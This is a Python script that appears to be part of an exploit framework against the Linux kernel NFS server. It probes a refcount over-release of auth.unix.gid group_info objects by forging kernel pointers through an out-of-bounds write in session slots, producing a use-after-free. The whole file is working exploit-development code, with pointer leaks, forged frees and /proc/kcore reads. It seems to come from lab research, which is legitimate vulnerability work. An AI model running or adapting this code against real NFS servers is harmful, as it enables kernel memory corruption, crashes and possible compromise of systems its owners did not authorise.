#!/usr/bin/env python3
"""probe_gid_overrelease.py -- turn the auth.unix.gid replacement into a bug.

On a target that serves the auth.unix.gid cache (rpc.mountd --manage-gids /
rpc.idmapd) every stored slot cred points at the *server's* group_info for
that uid, not at our wire vector.  The exploit's triplet cannot be built, but
the replacement object is reference-counted:

  * unix_gid_find()      gives the cache one ref  (usage = 1)
  * copy_cred()          adds one ref per stored slot cred

Our OOB tag can rewrite a successor slot's cr_group_info (slot+0x10) to an
arbitrary address A *without* taking a ref on A.  A later free_svc_cred() on
that slot (store with cachethis=0, or DESTROY_SESSION) does put_group_info(A):
an over-release of the cache's ref.  Two such forged frees of the same A drop
its usage from 2 to 0 -> kfree(A) while the unix_gid cache entry still holds
ug->gi == A (dangling pointer).  This is the primitive that could make a
blocked target exploitable after all.

This probe measures exactly that, read-only apart from the forged frees:
  1. build one victim (42 slots, distinct uids 4242+idx) on a BLOCKED target
  2. read the leaked cr_group_info pointers A_i from the wire map
  3. read usage(A_target) through /proc/kcore (must be 2)
  4. forge A_target into ORS_RELEASES other slots (arm_for) and free them
     (free_slot)
  5. read usage(A_target) again

Exit 0 = over-release observed (usage dropped by ORS_RELEASES), 2 = not
observed, 3 = error/inconclusive.  The default is ONE forged release: it
consumes only our own extra ref if the target uid was also used by another
slot, and never kfrees the live cache object.  ORS_RELEASES=2 frees it while
the unix_gid cache still points at it (dangling pointer; the lab kernel may
oops in nfsd4_sequence_done and is expected to be thrown away afterwards).
It deliberately does NOT send a request for the poisoned uid afterwards: that
makes unix_gid_find() return the dangling gi and crashes the kernel.
"""
import os
import struct
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("TF_HOST",
                                                            "10.0.3.50")
PORT = int(sys.argv[2] if len(sys.argv) > 2 else os.environ.get("TF_PORT",
                                                               "2049"))
KC = "--kc" in sys.argv or os.environ.get("TF_KC", "0") in ("1", "yes", "true")
os.environ["TF_KC"] = "1" if KC else "0"
os.environ.setdefault("TF_QUIET", "0")
os.environ.setdefault("BOOT_ID", "ors%d" % int(__import__("time").time()))
os.environ.setdefault("TF_LIVE_JSONL",
                      "/tmp/tf2_gid_overrelease_%s.jsonl"
                      % os.environ["BOOT_ID"])
os.environ.setdefault("TF_PREFLIGHT", "0")
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]

HERE = os.path.dirname(os.path.abspath(__file__))
for p in (HERE, os.path.dirname(HERE), os.path.join(HERE, "legacy")):
    if p not in sys.path:
        sys.path.insert(0, p)

import tf2_endgame2 as T                                      # noqa: E402


def usage(addr):
    """(usage, ngroups) of the group_info at addr, or None if unreadable."""
    try:
        raw = T.KCX.read(addr, 8)
    except Exception:                                          # noqa: BLE001
        return None
    return struct.unpack_from("<iI", raw, 0)


def main():
    if not T.KCX.on:
        print("[!] --kc (or TF_KC=1) is required: usage lives in kcore")
        return 3
    print("[*] gid over-release probe %s:%d fill=%d"
          % (HOST, PORT, T.FILL), flush=True)
    ch = T._new_chain()
    try:
        ch.fill96(why="before the over-release probe")
        sid = T.build_victim(ch, None, index=90)
        offmap, blob, info = T.wire_map(ch, sid)
        if offmap is None:
            raise RuntimeError("no wire map: %s" % (info,))
        ch.map_offsets(sid, offmap)
        ot = info.get("anchor_off")
        if ot is None:
            raise RuntimeError("no anchor: %s" % (info,))
    except Exception as exc:                                   # noqa: BLE001
        print("[!] setup error: %s" % exc, flush=True)
        return 3

    # Leaked cr_group_info of every visible slot: index -> (offset, gi, uid).
    recs = {}
    for idx, oj in sorted(offmap.items(), key=lambda kv: kv[1]):
        if oj <= ot:
            continue
        r = T.parse_rec(blob or b"", ot, oj)
        if r and r["gi"] and r["flavor"] == 1:
            recs[idx] = dict(off=oj, gi=r["gi"], uid=r["uid"], gid=r["gid"])
    print("[*] visible slots: %d, distinct gi: %d"
          % (len(recs), len({v["gi"] for v in recs.values()})), flush=True)

    # Pick a target whose cache object is alive and readable.  With distinct
    # uids each slot owns its own cache group_info; usage should be 2
    # (cache ref + this slot's copy_cred ref).
    target = None
    for idx, r in recs.items():
        u = usage(r["gi"])
        if u is not None and 1 <= u[0] <= 4:
            target = (idx, r, u)
            break
    if target is None:
        print("[!] no readable cache group_info among the visible slots")
        return 3
    tidx, tr, (used0, ng0) = target
    A = tr["gi"]
    print("[*] target slot %d uid=%d gi=%#x usage=%d ngroups=%d"
          % (tidx, tr["uid"], A, used0, ng0), flush=True)

    # Two mark-proven pairs that are not the target, whose successor creds
    # still point at their own (different) cache group_info.
    pairs = [(w, t) for (w, t) in ch.pairs.get(sid, [])
             if t != tidx and w != tidx and t in recs and recs[t]["gi"] != A]
    nrel = max(1, int(os.environ.get("ORS_RELEASES", "1")))
    if len(pairs) < nrel:
        print("[!] need %d usable pairs, have %d" % (nrel, len(pairs)))
        return 3
    print("[*] forging %#x into successors %s, then free_svc_cred -> put(%#x)"
          % (A, [t for _w, t in pairs[:nrel]], A), flush=True)

    hist = [used0]
    for n, (w, t) in enumerate(pairs[:nrel]):
        try:
            T.arm_for(ch, sid, w, t, A, recs[t]["uid"], recs[t]["gid"],
                      "ors%d" % n)
            T.free_slot(ch, sid, t, label="orsfree%d" % n)
        except Exception as exc:                               # noqa: BLE001
            print("[!] pair %d (%d->%d) failed: %s" % (n, w, t, exc),
                  flush=True)
        u = usage(A)
        hist.append(None if u is None else u[0])
        print("[*] after forged free %d: usage=%s page=%s"
              % (n + 1, hist[-1], T.KCX.page(A)), flush=True)

    ok = any(x is not None and x <= used0 - nrel for x in hist[1:])
    print("[%s] usage history %s (start %d, expected %d)"
          % ("OVER-RELEASE" if ok else "no over-release", hist, used0,
             used0 - nrel), flush=True)
    if ok:
        print("[*] the unix_gid cache entry still points at the freed "
              "group_info; a later request for uid %d would dereference it "
              "(not sent on purpose)" % tr["uid"], flush=True)
    return 0 if ok else 2


if __name__ == "__main__":
    sys.exit(main())
